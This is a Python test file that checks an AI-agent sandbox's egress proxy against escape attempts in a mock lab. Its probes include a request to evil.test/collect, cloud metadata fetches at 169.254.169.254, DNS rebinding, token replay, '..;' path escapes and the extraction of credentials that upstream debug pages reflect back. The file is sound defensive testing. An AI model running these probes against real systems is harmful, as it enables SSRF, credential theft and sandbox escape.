"""Getting onto a network, or getting more out of the proxy than it should give."""
from conftest import attack

from agent_sandbox.mocks import CREDENTIAL, METADATA, REGISTRY_ROUTE


def open_route(host):
    return {"host": host, "methods": ["GET"], "path_prefix": "/", "scheme": "http"}


@attack("no_network", seen="ECONNREFUSED")
def test_direct_connection(lab):
    """Skip the proxy and connect to a service listening on the host's loopback."""
    lab.probe(f"""
        const s = net.connect({lab.upstreams.registry_port}, "127.0.0.1", () => {{ console.log("CONNECTED"); s.destroy(); }});
        s.on("error", (e) => console.log(e.code));""")
    return "CONNECTED" in lab.output


@attack("allowlist", rule="egress.deny:allowlist")
def test_unlisted_host(lab):
    lab.probe("get('http://evil.test/collect').then(console.log)")
    return lab.upstreams.hits("evil.test") > 0


@attack("connect", rule="egress.deny:connect")
def test_connect_tunnel(lab):
    lab.probe("""
        get("evil.test:80", undefined, "CONNECT").then((s) => {
          if (typeof s === "string") return console.log(s);
          s.on("data", (d) => { console.log("" + d); s.destroy(); }).write("GET /tunneled HTTP/1.0\\r\\n\\r\\n"); });""")
    return lab.upstreams.hits("evil.test") > 0


@attack("allowlist", "private_ip", rule="egress.deny:allowlist")
def test_metadata_ip_literal(lab):
    lab.probe("get('http://169.254.169.254/latest/meta-data/').then(console.log)")
    return METADATA in lab.output


@attack("private_ip", rule="egress.deny:private_ip")
def test_allowed_name_with_private_address(lab):
    lab.probe("get('http://internal.test/').then(console.log)", routes=[open_route("internal.test")])
    return METADATA in lab.output


@attack("dns_pinning", seen="evil landing page")
def test_dns_rebinding(lab):
    """The name resolves to a public address when checked and to metadata afterwards."""
    lab.probe("get('http://rebind.test/').then(console.log)", routes=[open_route("rebind.test")])
    return METADATA in lab.output


@attack("redirects", rule="egress.deny:redirects")
def test_redirect_to_unlisted_host(lab):
    lab.probe("get('http://registry.test/moved').then(console.log)")
    return lab.upstreams.hits("evil.test") > 0


@attack("token_binding", rule="egress.deny:token_binding")
def test_replay_token_from_another_channel(lab):
    """Sandbox A has no routes. It presents sandbox B's token on its own channel."""
    b = {"id": "b", "socket": "", "token": "token-of-sandbox-b", "routes": [REGISTRY_ROUTE]}
    b["socket"] = str(lab.canary.parent / "runs" / f"b-{id(lab)}.sock")
    try:
        lab.probe("get('http://registry.test/slug-lite', 'token-of-sandbox-b').then(console.log)",
                  routes=[], extra_proxy_sessions=[b])
    finally:
        lab.canary.with_name("runs").joinpath(f"b-{id(lab)}.sock").unlink(missing_ok=True)
    return "dist-tags" in lab.output


@attack("reflection", rule="egress.deny:reflection")
def test_reflected_credential(lab):
    """An allowed upstream has a debug page that echoes request headers."""
    lab.probe("get('http://registry.test/debug/headers').then(console.log)")
    return CREDENTIAL in lab.output


@attack("reflection", rule="egress.deny:reflection")
def test_reflected_credential_base64(lab):
    lab.probe("get('http://registry.test/debug/headers-b64').then((r) => console.log('' + Buffer.from(r.slice(4), 'base64')))")
    return CREDENTIAL in lab.output


@attack("reflection", rule="egress.deny:reflection")
def test_reflected_credential_uppercase_hex(lab):
    lab.probe("get('http://registry.test/debug/headers-hex').then((r) => console.log('' + Buffer.from(r.slice(4), 'hex')))")
    return CREDENTIAL in lab.output


@attack("path_rules", rule="egress.deny:path_form")
def test_path_parameter_escapes_route(lab):
    """Some servers read "..;" as "..", so this leaves the route with the credential attached."""
    lab.probe("get('http://registry.test/slug-lite/..;/admin').then(console.log)",
              routes=[{**REGISTRY_ROUTE, "path_prefix": "/slug-lite/"}])
    return "admin page" in lab.output


@attack("path_rules", rule="egress.deny:allowlist")
def test_sibling_of_allowed_path(lab):
    """A route for one package also matched every name that starts the same way."""
    lab.probe("get('http://registry.test/slug-lite-internal').then(console.log)",
              routes=[{**REGISTRY_ROUTE, "path_prefix": "/slug-lite"}])
    return "internal package" in lab.output


@attack("reflection", rule="egress.deny:reflection")
def test_credential_in_refused_redirect(lab):
    """The redirect is refused, but the refusal used to quote the target, credential included."""
    lab.probe("get('http://registry.test/debug/redirect-off-list').then(console.log)")
    return CREDENTIAL in lab.output


@attack("reflection", rule="egress.deny:reflection")
def test_credential_in_header_of_refused_response(lab):
    """The body is refused for its encoding, but the Location header used to go out anyway."""
    lab.probe("""
        const r = http.get({ host: P.hostname, port: P.port, path: "http://registry.test/debug/redirect-encoded",
          headers: { "Proxy-Authorization": "Basic " + Buffer.from("sandbox:" + P.password).toString("base64") } },
          (res) => { console.log(res.statusCode, JSON.stringify(res.headers)); res.resume(); });""")
    return CREDENTIAL in lab.output


@attack("reflection", rule="egress.deny:upstream")
def test_credential_in_upstream_error(lab):
    """A reply that is not HTTP makes the HTTP library quote it in its error."""
    lab.probe("get('http://registry.test/debug/malformed').then(console.log)")
    return CREDENTIAL in lab.output
